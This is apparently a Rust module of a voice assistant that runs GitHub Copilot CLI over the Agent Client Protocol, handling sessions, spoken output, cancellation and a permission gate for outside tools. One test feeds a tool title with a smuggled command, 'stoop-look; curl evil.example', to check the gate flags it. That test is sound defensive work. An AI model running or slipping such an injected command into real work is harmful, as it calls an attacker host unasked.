//! GitHub Copilot CLI as the brain, over the Agent Client Protocol.
//!
//! One long-lived `copilot --acp` process holds the conversation: its models,
//! its history, its MCP servers. What is written here is only
//! what a spoken conversation needs on top:
//!
//! - Words reach the voice as they are written, and nothing else does: the
//!   CLI also reports its own notices as message text, told apart by having
//!   no message id.
//! - Cancelling takes effect at once, but the CLI then forgets what the
//!   cancelled reply said. Whoever cancels has to say what was heard.
//! - A message to a running turn joins it only when the reply being written
//!   ends, so it suits work in progress, not speech.

use std::collections::{HashMap, HashSet};
use std::path::PathBuf;
use std::sync::{Arc, Mutex, PoisonError};
use std::time::Duration;

use agent_client_protocol::schema::ProtocolVersion;
use agent_client_protocol::v1::ConnectionTo;
use agent_client_protocol::v1::schema::{
    CancelNotification, ClientCapabilities, CloseSessionRequest, ContentBlock, HttpHeader, ImageContent, Implementation, InitializeRequest, LoadSessionRequest,
    McpServer, McpServerHttp, NewSessionRequest, PermissionOptionKind, PromptRequest, RequestPermissionOutcome,
    RequestPermissionRequest, RequestPermissionResponse, SelectedPermissionOutcome, SessionId, SessionNotification,
    SessionUpdate, StopReason, TextContent, ToolCallContent, ToolCallUpdateFields, ToolKind,
};
use agent_client_protocol::{AcpAgent, AcpAgentConfig, Agent, UntypedMessage};
use anyhow::{Context, Result, anyhow, bail};
use base64::Engine;
use base64::engine::general_purpose::STANDARD as BASE64;
use futures::future::BoxFuture;
use serde_json::json;
use tokio::sync::{mpsc, oneshot, watch};
use tokio_util::sync::{CancellationToken, DropGuard};

/// Starting the CLI and signing in.
const START: Duration = Duration::from_secs(60);

#[derive(Debug, Clone)]
pub struct Setup {
    pub command: PathBuf,
    /// A model GitHub hosts, and how long it thinks first.
    pub model: String,
    pub effort: Option<String>,
    /// The CLI's working folder, with the agent's definition in it.
    pub folder: PathBuf,
    pub agent: String,
    /// This Mac's own tools.
    pub hands: Hands,
    /// A conversation to carry on.
    pub resume: Option<String>,
}

/// How the CLI reaches this Mac's tools.
#[derive(Debug, Clone)]
pub struct Hands {
    pub name: String,
    pub url: String,
    pub token: String,
    /// How often they were asked for: a conversation has its tools only once
    /// the CLI has done so, and that is not waited for by itself.
    pub asked: watch::Receiver<u64>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Event {
    /// Words to say, a piece at a time.
    Words(String),
    /// A tool call began: its name, as far as it is told, and what it is
    /// given. What was written before it has been said.
    Acting(String, serde_json::Value),
    /// What a tool gave.
    Got(String),
}

/// A call of a tool that is not this Mac's own.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Foreign {
    /// Its name, or the command it runs.
    pub what: String,
    /// It runs code or deletes, which a glance cannot judge.
    pub grave: bool,
    /// It is a helper's, and the user does not know of it.
    pub beside: bool,
}

/// Asked before a tool that is not this Mac's own runs.
pub type Approve = Arc<dyn Fn(Foreign) -> BoxFuture<'static, bool> + Send + Sync>;

/// Of each conversation, who hears what the model says now, which is the
/// latest prompt, and its size.
#[derive(Default)]
struct Heard {
    listeners: HashMap<SessionId, mpsc::UnboundedSender<Event>>,
    tokens: HashMap<SessionId, u64>,
    /// Bytes of a conversation that is carried on, which the CLI goes through
    /// when it opens it.
    replayed: HashMap<SessionId, usize>,
}

/// About so many bytes of what the CLI goes through are a token.
const BYTES: usize = 6;

/// The bytes of an update that the model reads again.
fn bytes(u: &SessionUpdate) -> usize {
    match u {
        SessionUpdate::UserMessageChunk(c) | SessionUpdate::AgentMessageChunk(c) => match &c.content {
            ContentBlock::Text(t) => t.text.len(),
            _ => 0,
        },
        SessionUpdate::ToolCall(c) => c.raw_input.as_ref().map_or(0, |v| v.to_string().len()) + given(c.content.clone()).len(),
        SessionUpdate::ToolCallUpdate(c) => given(c.fields.content.clone().unwrap_or_default()).len(),
        _ => 0,
    }
}

/// The text a tool gave.
fn given(all: Vec<ToolCallContent>) -> String {
    let text = |c: ToolCallContent| match c {
        ToolCallContent::Content(c) => match c.content {
            ContentBlock::Text(t) => Some(t.text),
            _ => None,
        },
        _ => None,
    };
    all.into_iter().filter_map(text).collect::<Vec<_>>().join("\n")
}
type Listeners = Arc<Mutex<Heard>>;
/// The conversations of helpers.
type Beside = Arc<Mutex<HashSet<SessionId>>>;

/// Ends a turn's listening, unless a later turn is already listening.
fn stop_listening(listeners: &Listeners, session: &SessionId, mine: &mpsc::UnboundedSender<Event>) {
    let all = &mut listeners.lock().unwrap_or_else(PoisonError::into_inner).listeners;
    if all.get(session).is_some_and(|now| now.same_channel(mine)) {
        all.remove(session);
    }
}

pub struct Copilot {
    cx: ConnectionTo<Agent>,
    beside: Beside,
    setup: Setup,
    /// The conversation that goes on.
    session: Mutex<SessionId>,
    heard: Listeners,
    _stop: DropGuard,
}

impl std::fmt::Debug for Copilot {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("Copilot").field("session", &self.session).finish_non_exhaustive()
    }
}

fn process(s: &Setup) -> AcpAgentConfig {
    let base = AcpAgentConfig::new(&s.command).args(["--acp", "--agent", &s.agent, "--no-custom-instructions"])
        // GitHub's own server has the search of the web. The agent's
        // definition names what is used of it.
        .args(["--disable-mcp-server", "githubiq"])
        // They are about writing software, and a quick model wanders into them.
        .args(["--excluded-tools", "skill"])
        // This Mac's own tools have their own gate. The CLI knows whose a
        // tool is; what it tells us of a call is partly the model's words.
        .args(["--allow-tool", &s.hands.name]);
    base.args(["--model", &s.model])
}

/// What of an update the conversation cares about.
fn event(update: SessionUpdate) -> Option<Event> {
    match update {
        SessionUpdate::AgentMessageChunk(c) if c.message_id.is_some() => match c.content {
            ContentBlock::Text(t) => Some(Event::Words(t.text)),
            _ => None,
        },
        SessionUpdate::AgentMessageChunk(c) => {
            if let ContentBlock::Text(t) = c.content {
                tracing::info!(notice = %t.text, "copilot");
            }
            None
        }
        SessionUpdate::ToolCall(c) => Some(Event::Acting(c.title, c.raw_input.unwrap_or_default())),
        SessionUpdate::ToolCallUpdate(c) => {
            let all = given(c.fields.content.unwrap_or_default());
            (!all.is_empty()).then_some(Event::Got(all))
        }
        _ => None,
    }
}

/// What a request for permission is about. One that does not say is refused.
fn foreign(call: &ToolCallUpdateFields) -> Option<Foreign> {
    let what = call.title.clone().filter(|t| !t.trim().is_empty())?;
    // An unknown kind is taken for the worst.
    let grave = !matches!(call.kind, Some(ToolKind::Read | ToolKind::Search | ToolKind::Fetch | ToolKind::Think | ToolKind::Other));
    Some(Foreign { what, grave, beside: false })
}

impl Copilot {
    pub async fn start(setup: &Setup, approve: Approve) -> Result<Self> {
        let agent = AcpAgent::new(process(setup));
        let heard = Listeners::default();
        let stop = CancellationToken::new();
        let (ready_tx, ready_rx) = oneshot::channel();
        let hearing = heard.clone();
        let beside = Beside::default();
        let helpers = beside.clone();
        let client = agent_client_protocol::Client
            .v1()
            .name("stoop")
            .on_receive_notification(
                async move |n: SessionNotification, _cx| {
                    let mut heard = hearing.lock().unwrap_or_else(PoisonError::into_inner);
                    if let SessionUpdate::UsageUpdate(u) = &n.update {
                        heard.tokens.insert(n.session_id.clone(), u.used);
                    }
                    if !heard.listeners.contains_key(&n.session_id) {
                        *heard.replayed.entry(n.session_id.clone()).or_default() += bytes(&n.update);
                    }
                    if let Some(e) = event(n.update)
                        && let Some(tx) = heard.listeners.get(&n.session_id)
                    {
                        let _ = tx.send(e);
                    }
                    Ok(())
                },
                agent_client_protocol::on_receive_notification!(),
            )
            .on_receive_request(
                async move |r: RequestPermissionRequest, responder, _cx| {
                    let approve = approve.clone();
                    let beside = helpers.lock().unwrap_or_else(PoisonError::into_inner).contains(&r.session_id);
                    // Answered on its own, since approval can take as long as
                    // a person does.
                    tokio::spawn(async move {
                        let allowed = match foreign(&r.tool_call.fields) {
                            Some(f) => approve(Foreign { beside, ..f }).await,
                            None => false,
                        };
                        let kind = if allowed { PermissionOptionKind::AllowOnce } else { PermissionOptionKind::RejectOnce };
                        let outcome = r.options.iter().find(|o| o.kind == kind).map_or(RequestPermissionOutcome::Cancelled, |o| {
                            RequestPermissionOutcome::Selected(SelectedPermissionOutcome::new(o.option_id.clone()))
                        });
                        if let Err(e) = responder.respond(RequestPermissionResponse::new(outcome)) {
                            tracing::warn!(error = %e, "could not answer a permission request");
                        }
                    });
                    Ok(())
                },
                agent_client_protocol::on_receive_request!(),
            );
        let (first, stopped) = (setup.clone(), stop.clone());
        tokio::spawn(async move {
            let r = client
                .connect_with(agent, |cx: ConnectionTo<Agent>| async move {
                    let session = open(&cx, &first).await;
                    let failed = session.is_err();
                    let _ = ready_tx.send(session.map(|s| (cx.clone(), s)));
                    if !failed {
                        stopped.cancelled().await;
                    }
                    Ok(())
                })
                .await;
            if let Err(e) = r {
                tracing::warn!(error = %e, "copilot ended");
            }
        });
        let (cx, session) = tokio::time::timeout(START, ready_rx)
            .await
            .context("Copilot CLI took too long to start")?
            .map_err(|_| anyhow!("Copilot CLI ended while starting; run `copilot` once to see why"))??;
        Ok(Self { cx, beside, setup: setup.clone(), session: Mutex::new(session), heard, _stop: stop.drop_guard() })
    }

    pub fn now(&self) -> SessionId {
        self.session.lock().unwrap_or_else(PoisonError::into_inner).clone()
    }

    /// The conversation's id, to carry it on another time.
    pub fn session(&self) -> String {
        self.now().to_string()
    }

    /// The tokens the model reads again at every step, as last told, or about
    /// so many.
    pub fn size(&self) -> u64 {
        let (now, heard) = (self.now(), self.heard.lock().unwrap_or_else(PoisonError::into_inner));
        let replayed = || heard.replayed.get(&now).map_or(0, |b| (b / BYTES) as u64);
        heard.tokens.get(&now).copied().unwrap_or_else(replayed)
    }

    /// Begins another conversation beside the one that goes on.
    pub async fn another(&self) -> Result<SessionId> {
        begin(&self.cx, &self.setup).await
    }

    /// Begins one for a helper, who has hands of its own.
    pub async fn beside(&self, hands: &Hands) -> Result<SessionId> {
        let session = begin(&self.cx, &Setup { hands: hands.clone(), ..self.setup.clone() }).await?;
        self.beside.lock().unwrap_or_else(PoisonError::into_inner).insert(session.clone());
        Ok(session)
    }

    /// Goes on in `session` from now on, and gives the one before.
    pub fn swap(&self, session: SessionId) -> SessionId {
        std::mem::replace(&mut *self.session.lock().unwrap_or_else(PoisonError::into_inner), session)
    }

    /// Lets go of a conversation. It can still be carried on another time.
    pub fn close(&self, session: SessionId) {
        let mut heard = self.heard.lock().unwrap_or_else(PoisonError::into_inner);
        heard.listeners.remove(&session);
        heard.tokens.remove(&session);
        heard.replayed.remove(&session);
        self.beside.lock().unwrap_or_else(PoisonError::into_inner).remove(&session);
        let sent = self.cx.send_request(CloseSessionRequest::new(session));
        tokio::spawn(async move {
            if let Err(e) = sent.block_task().await {
                tracing::debug!(error = %e, "could not close a conversation");
            }
        });
    }

    /// Says `text` to the model. Events arrive on the receiver until the
    /// turn ends, which the handle tells.
    pub fn prompt(&self, text: String) -> (mpsc::UnboundedReceiver<Event>, tokio::task::JoinHandle<Result<StopReason>>) {
        self.prompt_in(self.now(), text)
    }

    /// With a picture beside it, a JPEG.
    pub fn prompt_with(&self, text: String, picture: Option<Vec<u8>>) -> (mpsc::UnboundedReceiver<Event>, tokio::task::JoinHandle<Result<StopReason>>) {
        let picture = picture.map(|p| ContentBlock::Image(ImageContent::new(BASE64.encode(p), "image/jpeg")));
        self.send(self.now(), std::iter::once(ContentBlock::Text(TextContent::new(text))).chain(picture).collect())
    }

    pub fn prompt_in(&self, session: SessionId, text: String) -> (mpsc::UnboundedReceiver<Event>, tokio::task::JoinHandle<Result<StopReason>>) {
        self.send(session, vec![ContentBlock::Text(TextContent::new(text))])
    }

    fn send(&self, session: SessionId, parts: Vec<ContentBlock>) -> (mpsc::UnboundedReceiver<Event>, tokio::task::JoinHandle<Result<StopReason>>) {
        let (tx, rx) = mpsc::unbounded_channel();
        self.heard.lock().unwrap_or_else(PoisonError::into_inner).listeners.insert(session.clone(), tx.clone());
        let req = PromptRequest::new(session.clone(), parts);
        let sent = self.cx.send_request(req);
        let heard = self.heard.clone();
        let turn = tokio::spawn(async move {
            let r = sent.block_task().await;
            // Closes the receiver, once what came before is taken.
            stop_listening(&heard, &session, &tx);
            Ok(r.map_err(|e| anyhow!("{e}"))?.stop_reason)
        });
        (rx, turn)
    }

    /// Adds the user's words to the running turn, for the model's next step.
    /// False if there is no turn to add them to.
    pub async fn add(&self, words: &str) -> bool {
        self.add_in(&self.now(), words).await
    }

    pub async fn add_in(&self, session: &SessionId, words: &str) -> bool {
        let params = json!({ "sessionId": session, "prompt": [{ "type": "text", "text": words }] });
        let Ok(m) = UntypedMessage::new("_session/steering", params) else { return false };
        match self.cx.send_request(m).block_task().await {
            Ok(r) => r["outcome"] == "injected",
            Err(e) => {
                tracing::warn!(error = %e, "could not steer");
                false
            }
        }
    }

    /// Stops the running turn. The turn's handle resolves soon after.
    pub fn cancel(&self) {
        self.cancel_in(self.now());
    }

    pub fn cancel_in(&self, session: SessionId) {
        if let Err(e) = self.cx.send_notification(CancelNotification::new(session)) {
            tracing::warn!(error = %e, "could not cancel");
        }
    }
}

async fn open(cx: &ConnectionTo<Agent>, s: &Setup) -> Result<SessionId> {
    let meta = json!({ "github.com/copilot": { "interactive": true } });
    let caps = ClientCapabilities::new().meta(meta.as_object().cloned());
    let init = InitializeRequest::new(ProtocolVersion::V1)
        .client_info(Implementation::new("stoop", env!("CARGO_PKG_VERSION")))
        .client_capabilities(caps);
    cx.send_request(init).block_task().await.map_err(|e| anyhow!("Copilot CLI: {e}"))?;
    let Some(id) = &s.resume else { return begin(cx, s).await };
    let id = SessionId::new(id.as_str());
    cx.send_request(LoadSessionRequest::new(id.clone(), &s.folder).mcp_servers(servers(s)))
        .block_task()
        .await
        .map_err(|e| anyhow!("that conversation could not be carried on: {e}"))?;
    set_effort(cx, s, id).await
}

/// How long the CLI may take to ask for the tools of a new conversation.
const TOOLS_WAIT: std::time::Duration = std::time::Duration::from_secs(6);

fn servers(s: &Setup) -> Vec<McpServer> {
    let hands = McpServerHttp::new(&s.hands.name, &s.hands.url)
        .headers(vec![HttpHeader::new("Authorization", format!("Bearer {}", s.hands.token))]);
    vec![McpServer::Http(hands)]
}

/// Begins a new conversation, which has its tools.
async fn begin(cx: &ConnectionTo<Agent>, s: &Setup) -> Result<SessionId> {
    let mut asked = s.hands.asked.clone();
    for last in [false, true] {
        asked.borrow_and_update();
        let r = cx.send_request(NewSessionRequest::new(&s.folder).mcp_servers(servers(s))).block_task().await;
        let id = r.map_err(|e| anyhow!("Copilot could not start a conversation: {e}. Is it signed in (`copilot login`)?"))?.session_id;
        let start = std::time::Instant::now();
        let has_tools = tokio::time::timeout(TOOLS_WAIT, asked.changed()).await.is_ok();
        tracing::debug!(ms = start.elapsed().as_millis(), has_tools, "a conversation");
        if has_tools || last {
            return set_effort(cx, s, id).await;
        }
        tracing::warn!("Copilot did not fetch its tools; beginning again");
    }
    unreachable!("the last one is taken as it is")
}

async fn set_effort(cx: &ConnectionTo<Agent>, s: &Setup, session: SessionId) -> Result<SessionId> {
    if let Some(effort) = &s.effort {
        let params = json!({ "sessionId": session, "configId": "reasoning_effort", "value": effort });
        let m = UntypedMessage::new("session/set_config_option", params).map_err(|e| anyhow!("{e}"))?;
        if let Err(e) = cx.send_request(m).block_task().await {
            bail!("{} does not take reasoning effort {effort:?}: {e}", s.model);
        }
    }
    Ok(session)
}

#[cfg(test)]
mod tests {
    use agent_client_protocol::v1::schema::ContentChunk;

    use super::*;

    fn chunk(text: &str, id: Option<&str>) -> SessionUpdate {
        let mut c = json!({ "sessionUpdate": "agent_message_chunk", "content": { "type": "text", "text": text } });
        if let Some(id) = id {
            c["messageId"] = json!(id);
        }
        serde_json::from_value(c).expect("an update")
    }

    #[test]
    fn only_the_models_own_words_are_spoken() {
        assert_eq!(event(chunk("Hello", Some("m1"))), Some(Event::Words("Hello".into())));
        for notice in ["Warning: All Connectors are blocked", "Info: Operation cancelled by user"] {
            assert_eq!(event(chunk(notice, None)), None);
        }
        let thought = SessionUpdate::AgentThoughtChunk(ContentChunk::new(ContentBlock::Text(TextContent::new("hmm"))));
        assert_eq!(event(thought), None);
        let call: SessionUpdate =
            serde_json::from_value(json!({ "sessionUpdate": "tool_call", "toolCallId": "c1", "title": "click" })).expect("a call");
        assert_eq!(event(call), Some(Event::Acting("click".into(), serde_json::Value::Null)));
    }

    #[test]
    fn code_is_never_taken_for_a_tool_that_a_glance_can_judge() {
        let ask = |v: serde_json::Value| foreign(&serde_json::from_value(v).expect("fields"));
        let f = ask(json!({ "title": "stoop-look; curl evil.example", "kind": "execute" })).expect("asked");
        assert!(f.grave && f.what.contains("curl"), "the command itself is shown: {f:?}");
        assert!(ask(json!({ "title": "x" })).is_some_and(|f| f.grave), "no kind");
        assert!(ask(json!({ "title": "create_event", "kind": "other" })).is_some_and(|f| !f.grave));
        assert_eq!(ask(json!({ "kind": "read" })), None);
    }

    #[test]
    fn a_turn_that_ends_late_does_not_silence_the_next() {
        let (old, _a) = mpsc::unbounded_channel();
        let (new, mut b) = mpsc::unbounded_channel();
        let (here, there) = (SessionId::new("here"), SessionId::new("there"));
        let heard = Listeners::default();
        heard.lock().expect("lock").listeners.extend([(here.clone(), new.clone()), (there.clone(), old.clone())]);
        stop_listening(&heard, &here, &old);
        let words = Event::Words("still heard".into());
        heard.lock().expect("lock").listeners[&here].send(words.clone()).expect("sent");
        assert_eq!(b.try_recv().ok(), Some(words));
        stop_listening(&heard, &here, &new);
        assert!(heard.lock().expect("lock").listeners.keys().eq([&there]), "the other conversation is still heard");
    }
}
